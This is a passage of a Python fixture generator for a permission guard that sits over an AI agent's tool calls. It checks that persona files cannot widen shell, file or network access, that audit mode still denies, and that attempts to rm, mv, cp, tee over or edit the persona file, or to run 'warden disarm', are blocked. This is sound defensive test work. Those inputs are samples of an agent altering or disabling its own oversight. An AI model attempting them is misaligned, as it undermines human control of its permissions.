    wider = persona(file_read=["/**"], shell_allowlist=ALLOW + ["curl"], network=True)
    case("persona cannot widen the shell allowlist", bash("curl https://example.org"), wider)
    case("persona cannot widen file read", payload("Read", {"file_path": "/etc/hostname"}), wider)
    case(
        "persona cannot widen network",
        payload("WebFetch", {"url": "https://example.org", "prompt": "x"}),
        wider,
    )
    case("a head both allow", bash("git status"), wider)
    case("persona without shell", bash("ls"), persona(shell=False))
    case(
        "persona narrows mcp",
        payload("mcp__github__list_issues", {}),
        persona(mcp_allowlist=[]),
    )
    case(
        "persona deadline passed",
        payload("Read", {"file_path": "/work/a"}),
        persona(deadline="2020-01-01T00:00:00Z"),
    )
    old = {
        NARROW_PATH: {
            "text": json.dumps({"mode": "enforce", "allow_outbound_without_approval": False})
        }
    }
    case("old two-key file", payload("Read", {"file_path": "/work/a"}), old)
    case("not json", payload("Read", {"file_path": "/work/a"}), {NARROW_PATH: {"text": "not json"}})
    case("a json list", payload("Read", {"file_path": "/work/a"}), {NARROW_PATH: {"text": "[]"}})
    case(
        "missing file",
        payload("Read", {"file_path": "/work/a"}),
        {"persona/other.json": {"text": "{}"}},
    )
    case(
        "symlinked file",
        payload("Read", {"file_path": "/work/a"}),
        {
            "persona/real.json": {"text": json.dumps(envelope("persona"))},
            NARROW_PATH: {"symlink": "{ROOT}/persona/real.json"},
        },
    )
    case("a directory", payload("Read", {"file_path": "/work/a"}), {NARROW_PATH: {"dir": True}})
    case(
        "no session envelope",
        payload("Read", {"file_path": "/work/a"}),
        persona(file_read=["/**"]),
        envelopes={},
    )
    pinned = {"default": envelope(), "s9": envelope("env_s9", file_read=["/work/**", "/data/**"])}
    case(
        "pinned session inside both",
        payload("Read", {"file_path": "/data/x"}),
        persona(file_read=["/data/**"]),
        envelopes=pinned,
        pin="s9",
    )
    case(
        "pinned session outside the persona",
        payload("Read", {"file_path": "/work/x"}),
        persona(file_read=["/data/**"]),
        envelopes=pinned,
        pin="s9",
    )
    # A persona deny is hard in every mode: audit does not open it up.
    case(
        "audit mode still denies outside the persona",
        payload("Read", {"file_path": "/work/src/a.py"}),
        docs,
        mode="audit",
    )
    case(
        "audit mode allows inside both",
        payload("Read", {"file_path": "/work/docs/a.md"}),
        docs,
        mode="audit",
    )
    case(
        "audit mode still denies on a bad persona file",
        payload("Read", {"file_path": "/work/docs/a.md"}),
        old,
        mode="audit",
    )
    case(
        "audit mode still denies a persona without shell",
        bash("ls"),
        persona(shell=False),
        mode="audit",
    )
    # The persona folder is protected as the warden's state is: a run whose
    # envelopes both allow writes there still cannot change its persona.
    open_perms = {
        "file_read": ["/**"],
        "file_write": ["/**"],
        "shell_allowlist": ALLOW + ["rm", "mv", "cp", "tee"],
    }
    opened = {"default": envelope("env_open", **open_perms)}
    pfile = "{ROOT}/" + NARROW_PATH
    for label, stdin in (
        ("write the persona envelope", payload("Write", {"file_path": pfile, "content": "{}"})),
        (
            "edit the persona envelope",
            payload("Edit", {"file_path": pfile, "old_string": "a", "new_string": "b"}),
        ),
        ("rm the persona envelope", bash(f"rm {pfile}")),
        ("mv the persona folder", bash("mv {ROOT}/persona {ROOT}/persona.old")),
        ("cp over the persona envelope", bash(f"cp /work/a {pfile}")),
        ("tee into the persona envelope", bash(f"echo x | tee {pfile}")),
    ):
        case(f"guard: {label}", stdin, persona(**open_perms), envelopes=opened)
    case(
        "guard: a write beside the persona folder runs",
        payload("Write", {"file_path": "{ROOT}/other/a", "content": "x"}),
        persona(**open_perms),
        envelopes=opened,
    )
    case(
        "standing rule still denies first",
        bash("daisugi warden disarm"),
        persona(shell_allowlist=ALLOW + ["daisugi"]),
    )


def oracle_digest(src: Path | None = None) -> str:
    """The SHA-256 of the oracle's rule modules, in WARDEN_ORACLE's order."""
    base = src or Path(__file__).resolve().parent.parent / "src" / "opendaisugi"
    h = hashlib.sha256()
    for name in WARDEN_ORACLE:
        h.update(name.encode() + b"\0")
        h.update((base / name).read_bytes())
    return h.hexdigest()


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--out", type=Path, default=FIXTURE_DIR)
    ap.add_argument(
        "--check", action="store_true", help="run every case twice and fail on any difference"
    )
    ap.add_argument(
        "--resume",
        action="store_true",
        help="reuse the answers a run cut short saved; run only the rest",
    )
    ap.add_argument(
        "--only",
        default="",
        help="run only the cases whose name contains this; keep every other "
        "case's line from the fixture as it is",
    )
    args = ap.parse_args()
    cases = build_cases()
    names = [c["name"] for c in cases]
    dup = {n for n in names if names.count(n) > 1}
    if dup:
        raise SystemExit(f"duplicate case names: {sorted(dup)}")
    kept: list[dict[str, Any]] = []
    if args.only:
        wanted = set(names)
        fixture = args.out / "cases.jsonl"
        if fixture.exists():
            for ln in fixture.read_text(encoding="utf-8").splitlines():
                old = json.loads(ln)
                if args.only not in old["name"] and old["name"] in wanted:
                    kept.append(old)
        cases = [c for c in cases if args.only in c["name"]]
    SCRATCH.mkdir(parents=True, exist_ok=True)
    out_lines = []
    cmd = python_warden_cmd()
    # Each answer is saved as it is made, so a run cut short can go on
    # with --resume. A finished run deletes the file.
    cache_path = SCRATCH / "gen-cache.jsonl"
    cached: dict[str, Any] = {}
    if args.resume and cache_path.exists():
        for ln in cache_path.read_text(encoding="utf-8").splitlines():
            if ln.strip():
                rec = json.loads(ln)
                cached[rec["key"]] = rec["obs"]
    elif cache_path.exists():
        cache_path.unlink()
    for i, c in enumerate(cases):
        work = fixed_root(SCRATCH, f"g/{i:04d}")
        key = case_id(c)
        if key in cached and not args.check:
            obs = cached[key]
        else:
            obs, _ = run_case(c, cmd, work)
            with cache_path.open("a", encoding="utf-8") as fh:
                fh.write(json.dumps({"key": key, "obs": obs}) + "\n")
        if args.check:
            again, _ = run_case(c, cmd, work)
            if again != obs:
                raise SystemExit(f"case {c['name']!r} is not deterministic")
        body = dict(c)
        body["expect"] = {"summary": summary(obs), **obs}
        body["id"] = case_id(body)
        out_lines.append(body)
        print(
            f"{i + 1:4d}/{len(cases)} {summary(obs)['host_verdict']:5s} exit={obs['exit']} {c['name']}",
            flush=True,
        )
    out_lines.extend(kept)
    out_lines.sort(key=lambda c: c["id"])
    args.out.mkdir(parents=True, exist_ok=True)
    path = args.out / "cases.jsonl"
    data = "".join(canonical_json(c) + "\n" for c in out_lines).encode("utf-8")
    path.write_bytes(data)
    manifest = {
        "v": CASE_VERSION,
        "count": len(out_lines),
        "sha256": hashlib.sha256(data).hexdigest(),
        "oracle_sha256": oracle_digest(),
    }
    (args.out / "cases.manifest.json").write_text(
        json.dumps(manifest, indent=1) + "\n", encoding="utf-8"
    )
    print(f"wrote {len(out_lines)} cases to {path}")
    shutil.rmtree(SCRATCH / "g", ignore_errors=True)
    cache_path.unlink(missing_ok=True)
    return 0


if __name__ == "__main__":
    os.environ.setdefault("CUDA_VISIBLE_DEVICES", "")
    raise SystemExit(main())
